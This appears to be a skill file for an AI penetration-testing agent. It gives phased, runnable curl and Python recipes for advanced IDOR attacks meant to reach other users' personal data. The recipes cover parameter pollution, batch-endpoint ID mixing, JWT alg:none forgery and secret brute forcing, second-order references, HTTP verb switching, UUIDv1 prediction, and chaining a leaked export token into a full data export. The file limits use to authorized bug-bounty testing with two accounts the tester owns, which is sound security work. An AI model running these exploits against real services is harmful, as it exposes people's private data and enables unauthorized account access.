---
name: idor-advanced
description: "Invoke this skill when basic IDOR testing has been done and deeper techniques are needed to find cross-user PII access: HTTP parameter pollution for IDOR bypass, mass assignment to hijack object ownership, indirect reference substitution (email/phone/username in path instead of ID), IDOR in batch/bulk API endpoints, UUID prediction and entropy analysis, JWT sub/user_id claim manipulation for cross-user data access, second-order IDOR via stored references, and IDOR chains where one vulnerability unlocks another. Bug bounty and authorized engagement use only."
---

# Advanced IDOR Techniques for PII Access

Under an **authorized** engagement, go beyond basic numeric ID substitution to find subtle cross-user data access vulnerabilities. Advanced IDOR patterns are often missed by automated scanners and basic testing because the access control bypass is non-obvious. All testing uses two accounts you control. Record one confirming response — never bulk-collect real user data.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Testing IDOR with two accounts you control (account A accessing B's resources) | Accessing real users' data beyond one confirming test case |
| Manipulating JWT claims with tokens you generated | Forging tokens to access random real users |
| Testing batch endpoints with IDs from your two test accounts | Including real user IDs in batch requests |

## Phase 1: Indirect reference IDOR

Instead of numeric ID, try substituting email/phone/username in path and body:

```bash
SESSION_A="<account-A-session>"
B_EMAIL="account-b@test.com"
B_PHONE="+6281234567890"
B_USERNAME="account_b_user"

TARGET="https://api.target.example.com"

# Email as reference in path
curl -s "${TARGET}/api/users/${B_EMAIL}/profile" -H "Cookie: session=${SESSION_A}" | jq .
curl -s "${TARGET}/api/account/${B_EMAIL}" -H "Cookie: session=${SESSION_A}" | jq .

# Phone number as reference
curl -s "${TARGET}/api/users/${B_PHONE}/info" -H "Cookie: session=${SESSION_A}" | jq .

# Username as reference
curl -s "${TARGET}/api/profile/${B_USERNAME}" -H "Cookie: session=${SESSION_A}" | jq .

# Substituting reference in request body
curl -s -X POST "${TARGET}/api/user/details" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"email\": \"${B_EMAIL}\"}" | jq .

curl -s -X POST "${TARGET}/api/user/details" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"phone\": \"${B_PHONE}\"}" | jq .
```

## Phase 2: HTTP parameter pollution IDOR

Send the same parameter twice — some frameworks use the first, some use the last, some merge them:

```bash
SESSION_A="<account-A-session>"
A_ID="<account-A-id>"
B_ID="<account-B-id>"
TARGET="https://api.target.example.com"

# Double parameter: server uses B's ID but authenticates with A's session
curl -s "${TARGET}/api/user/profile?user_id=${A_ID}&user_id=${B_ID}" \
  -H "Cookie: session=${SESSION_A}" | jq .

# Array notation
curl -s "${TARGET}/api/user/profile?user_id[]=${A_ID}&user_id[]=${B_ID}" \
  -H "Cookie: session=${SESSION_A}" | jq .

# Comma-separated in body
curl -s -X POST "${TARGET}/api/user/data" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"user_id\": \"${A_ID},${B_ID}\"}" | jq .

# ID in both path and body (body wins in some frameworks)
curl -s -X PUT "${TARGET}/api/user/${A_ID}" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"user_id\": \"${B_ID}\", \"action\": \"get_profile\"}" | jq .
```

## Phase 3: Batch/bulk endpoint IDOR

Batch endpoints often skip per-item authorization checks:

```bash
SESSION_A="<account-A-session>"
A_ID="<account-A-id>"
B_ID="<account-B-id>"
TARGET="https://api.target.example.com"

# Batch GET — mix your own ID with B's ID
curl -s -X POST "${TARGET}/api/users/batch" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"ids\": [\"${A_ID}\", \"${B_ID}\"]}" | jq .

# Bulk operation: does it process B's record?
curl -s -X POST "${TARGET}/api/users/bulk-get" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "[{\"id\": \"${A_ID}\"}, {\"id\": \"${B_ID}\"}]" | jq .

# Comma-separated IDs
curl -s "${TARGET}/api/users?ids=${A_ID},${B_ID}" \
  -H "Cookie: session=${SESSION_A}" | jq .

# Array IDs in query string
curl -s "${TARGET}/api/users?ids[]=${A_ID}&ids[]=${B_ID}" \
  -H "Cookie: session=${SESSION_A}" | jq .
```

## Phase 4: JWT claim manipulation

Modify JWT sub/user_id claim to access another user's data:

```bash
# Decode your JWT (no key needed to decode)
JWT="<your-jwt-token>"
HEADER=$(echo $JWT | cut -d. -f1 | base64 -d 2>/dev/null | jq .)
PAYLOAD=$(echo $JWT | cut -d. -f2 | base64 -d 2>/dev/null | jq .)
echo "Header: $HEADER"
echo "Payload: $PAYLOAD"

# Check what claim holds the user identity
# Common: sub, user_id, uid, id, userId, account_id

# Try algorithm=none bypass (if server accepts unsigned tokens)
HEADER_NONE=$(echo '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_')
# Modify payload to use B's user ID
B_ID="<account-B-id>"
PAYLOAD_MOD=$(echo $PAYLOAD | jq ".sub = \"${B_ID}\" | .user_id = \"${B_ID}\"" | base64 | tr -d '=' | tr '+/' '-_')
FAKE_JWT="${HEADER_NONE}.${PAYLOAD_MOD}."

curl -s "${TARGET}/api/user/me" \
  -H "Authorization: Bearer ${FAKE_JWT}" | jq .

# jwt_tool automated attack
jwt_tool "$JWT" -X a  # none algorithm
jwt_tool "$JWT" -C -d /usr/share/wordlists/rockyou.txt  # weak secret brute force
# If secret found, forge token with B's sub:
# jwt_tool "$JWT" -T  # tamper mode — modify sub/user_id claim
```

## Phase 5: Second-order IDOR via stored references

The object ID is embedded in another object's field, not directly in the URL:

```bash
SESSION_A="<account-A-session>"
B_ID="<account-B-id>"
TARGET="https://api.target.example.com"

# Step 1: Find an object that stores a user reference
# e.g., orders, messages, comments, notifications, shared documents
curl -s "${TARGET}/api/orders" -H "Cookie: session=${SESSION_A}" | jq '.[0]'
# Note if any field contains another user's ID: seller_id, recipient_id, assigned_to, etc.

# Step 2: Create a new object with B's ID as a stored reference
curl -s -X POST "${TARGET}/api/orders" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"product_id\": \"123\", \"seller_id\": \"${B_ID}\"}" | jq .

# Step 3: Retrieve the created object — does it expand B's PII?
ORDER_ID=$(curl -s -X POST "${TARGET}/api/orders" \
  -H "Cookie: session=${SESSION_A}" \
  -H "Content-Type: application/json" \
  -d "{\"product_id\": \"123\", \"seller_id\": \"${B_ID}\"}" | jq -r '.id')

curl -s "${TARGET}/api/orders/${ORDER_ID}" \
  -H "Cookie: session=${SESSION_A}" | jq '{seller: .seller, recipient: .recipient}'
# If B's email/phone/name appears in expanded seller object → second-order IDOR
```

## Phase 6: IDOR via method/verb switching

Different HTTP methods may bypass the same endpoint's authorization:

```bash
SESSION_A="<account-A-session>"
B_ID="<account-B-id>"
TARGET="https://api.target.example.com"

# GET is authorized, but HEAD/OPTIONS/PATCH may not check the same way
for method in GET HEAD POST PUT PATCH DELETE OPTIONS; do
  echo "=== $method ==="
  curl -s -X "$method" "${TARGET}/api/user/${B_ID}" \
    -H "Cookie: session=${SESSION_A}" \
    -H "Content-Type: application/json" \
    -o response_${method}.json -w "%{http_code}" 2>/dev/null
  echo ""
  jq '{email,phone,name,address}' response_${method}.json 2>/dev/null
done
```

## Phase 7: UUID entropy and prediction

Low-entropy UUIDs can be predicted:

```bash
# Collect your own object UUIDs from multiple uploads/actions
# Look for patterns: sequential, timestamp-based, predictable suffix

# Check UUID version
python3 - << 'EOF'
import uuid, sys

uuids = [
    "<your-uuid-1>",
    "<your-uuid-2>",
    "<your-uuid-3>",
]

for u in uuids:
    try:
        parsed = uuid.UUID(u)
        print(f"{u} → version={parsed.version}, variant={parsed.variant}, time={parsed.time if parsed.version==1 else 'N/A'}")
    except:
        print(f"{u} → not a standard UUID")

# Version 1 = timestamp-based → predictable
# Version 4 = random → check entropy
# Sequential-looking → enumerate neighbors
EOF

# If IDs are UUIDv1 (timestamp), enumerate nearby values
python3 - << 'EOF'
import uuid, time

# Your own UUID
my_uuid = uuid.UUID("<your-uuid>")
if my_uuid.version == 1:
    # Generate UUIDs from nearby timestamps
    my_time = my_uuid.time
    for delta in range(-10, 11):
        nearby_time = my_time + delta * 100000  # 10ms steps
        nearby = uuid.UUID(fields=(nearby_time & 0xFFFFFFFF, 
                                   (nearby_time >> 32) & 0xFFFF,
                                   ((nearby_time >> 48) & 0x0FFF) | 0x1000,
                                   my_uuid.clock_seq_hi_variant,
                                   my_uuid.clock_seq_low,
                                   my_uuid.node), version=1)
        print(str(nearby))
EOF
```

## Phase 8: IDOR chain — unlock one, reach another

One IDOR unlocks credentials or tokens that give access to a second, deeper IDOR:

```
Chain example:
1. IDOR on /api/user/{B_id}/export-token → get B's export token
2. Use B's export token on /api/export?token={B_token} → get B's full PII export
```

```bash
SESSION_A="<account-A-session>"
B_ID="<account-B-id>"
TARGET="https://api.target.example.com"

# Step 1: IDOR to get B's secondary token/key/reference
B_TOKEN=$(curl -s "${TARGET}/api/user/${B_ID}/export-token" \
  -H "Cookie: session=${SESSION_A}" | jq -r '.token // .export_key // .download_key')

echo "B's token: $B_TOKEN"

# Step 2: Use B's token to get their data (token not bound to session)
if [ -n "$B_TOKEN" ] && [ "$B_TOKEN" != "null" ]; then
  curl -s "${TARGET}/api/export/download?token=${B_TOKEN}" \
    | jq '{email, phone, id_card, address, name}' 2>/dev/null \
    | head -20
fi
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl | All IDOR request variants | Always available |
| jwt_tool | JWT claim manipulation and alg:none | Available after rebuild |
| python3 | UUID entropy analysis | Always available |
| Burp Autorize | Automated two-session IDOR scanning | Reference only |
| jq | Response field extraction | Always available |

## Completion self-check

- [ ] Indirect references (email/phone/username in path) were tested on all user endpoints.
- [ ] HTTP parameter pollution (double parameter, array notation) was tested.
- [ ] Batch/bulk endpoints were identified and tested with mixed account IDs.
- [ ] JWT claims were decoded; alg:none and weak secret were tested.
- [ ] Objects that store cross-user references were identified for second-order IDOR.
- [ ] All HTTP methods (GET/POST/PUT/PATCH/DELETE/HEAD) were tried on user endpoints.
- [ ] UUID/ID entropy was checked; sequential/timestamp-based IDs were noted.
- [ ] IDOR chains were mapped: does one IDOR unlock access for another?
- [ ] All testing used two test accounts you control.
